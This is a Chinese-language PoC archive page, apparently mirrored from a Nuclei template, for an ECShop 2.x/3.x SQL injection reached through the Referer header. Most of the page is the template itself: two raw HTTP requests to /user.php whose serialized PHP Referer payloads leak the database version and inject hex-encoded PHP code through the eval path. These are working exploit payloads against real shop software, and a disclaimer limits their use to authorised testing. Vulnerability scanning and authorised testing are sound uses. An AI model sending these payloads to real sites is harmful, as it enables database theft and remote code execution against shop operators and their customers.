---
title: 'ecshop-sqli: ECShop 2.x/3.x - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: shopex
product: ECShop
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecshop-sqli.yaml
biupoc_url: https://poc.biu.life/ti/wK-RcvogF0g2IZPk7ifbSLl7aDNDLatBYxfnsQAFA5g-XwyvRyKHjifDpir0vz88LrXuwPSahDb4wxJ87y6FLzc
references:
- https://pentest-tools.com/vulnerabilities-exploits/ecshop-2x-3x-sql-injection_25369
- https://www.exploit-db.com/exploits/8548
- https://www.ikow.cn/ecshop-payload/
- https://cloud.tencent.com/developer/article/2182731
- https://xuptsec.github.io/2018/09/18/%E4%BB%8ESQLi%E5%88%B0RCE-ecshop-2-x-3-x%E6%97%A0%E9%99%90%E5%88%B6getshell/
- https://github.com/ZpeakY/Vulhub-Reproduce/blob/master/ECShop%202.x3.x%20SQL%E6%B3%A8%E5%85%A5%E4%BB%BB%E6%84%8F%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.exploit-db.com/exploits/33960
- http://joker-vip.github.io/2021/07/15/ECShop%202.x3.x%20SQL%E6%B3%A8%E5%85%A5%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://ibukifalling.github.io/2021/12/16/ecshop2.7.3sqli/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=30992
---

# ecshop-sqli: ECShop 2.x/3.x - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wK-RcvogF0g2IZPk7ifbSLl7aDNDLatBYxfnsQAFA5g-XwyvRyKHjifDpir0vz88LrXuwPSahDb4wxJ87y6FLzc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ECShop
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ECShop 2.x and 3.x contains a SQL injection vulnerability which can allow an attacker to inject arbitrary SQL statements via the referer header field and the dangerous eval function, thus possibly allowing an attacker to obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: ecshop-sqli

info:
  name: ECShop 2.x/3.x - SQL Injection
  author: Lark-lab,ImNightmaree,ritikchaddha
  severity: critical
  description: |
    ECShop 2.x and 3.x contains a SQL injection vulnerability which can allow an attacker to inject arbitrary SQL statements via the referer header field and the dangerous eval function, thus possibly allowing an attacker to obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://titanwolf.org/Network/Articles/Article?AID=af15bee8-7afc-4bb2-9761-a7d61210b01a
    - https://phishingkittracker.blogspot.com/2019/08/userphp-ecshop-sql-injection-2017.html
    - http://www.wins21.com/mobile/blog/blog_view.html?num=1172
    - https://www.shutingrz.com/post/ad_hack-ec_exploit/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
    cpe: cpe:2.3:a:shopex:ecshop:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="ECShop"
    product: ecshop
    vendor: shopex
  tags: sqli,php,ecshop,vuln

http:
  - raw:
      - |
        GET /user.php?act=login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: 554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:72:"0,1 procedure analyse(extractvalue(rand(),concat(0x7e,version())),1)-- -";s:2:"id";i:1;}

      - |
        GET /user.php?act=login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Referer: 554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:107:"*/SELECT 1,0x2d312720554e494f4e2f2a,2,4,5,6,7,8,0x7b24617364275d3b706870696e666f0928293b2f2f7d787878,10-- -";s:2:"id";s:11:"-1' UNION/*";}554fcae493e564ee0dc75bdf2ebf94ca

    stop-at-first-match: true
    matchers:
      - type: word
        words:
          - '[error] =>'
          - '[0] => Array'
          - 'MySQL server error report:Array'
        condition: and
# digest: 4a0a00473045022100bf7cd55513b15e347aa3d35997a3810a4cf53e2e2fd159f4b3a453b10aee4d2c022003b88d11c104c6ee633d42ba6d436f1f807428b1e1a75d4a42ad8c57a60829d8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecshop-sqli-ecshop-2-x-3-x-sql-injection.yaml`](../../pocs/2025/2025_ecshop-sqli-ecshop-2-x-3-x-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecshop-sqli.yaml
- https://pentest-tools.com/vulnerabilities-exploits/ecshop-2x-3x-sql-injection_25369
- https://www.exploit-db.com/exploits/8548
- https://www.ikow.cn/ecshop-payload/
- https://cloud.tencent.com/developer/article/2182731
- https://xuptsec.github.io/2018/09/18/%E4%BB%8ESQLi%E5%88%B0RCE-ecshop-2-x-3-x%E6%97%A0%E9%99%90%E5%88%B6getshell/
- https://github.com/ZpeakY/Vulhub-Reproduce/blob/master/ECShop%202.x3.x%20SQL%E6%B3%A8%E5%85%A5%E4%BB%BB%E6%84%8F%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.exploit-db.com/exploits/33960
- http://joker-vip.github.io/2021/07/15/ECShop%202.x3.x%20SQL%E6%B3%A8%E5%85%A5%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
- https://ibukifalling.github.io/2021/12/16/ecshop2.7.3sqli/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=30992
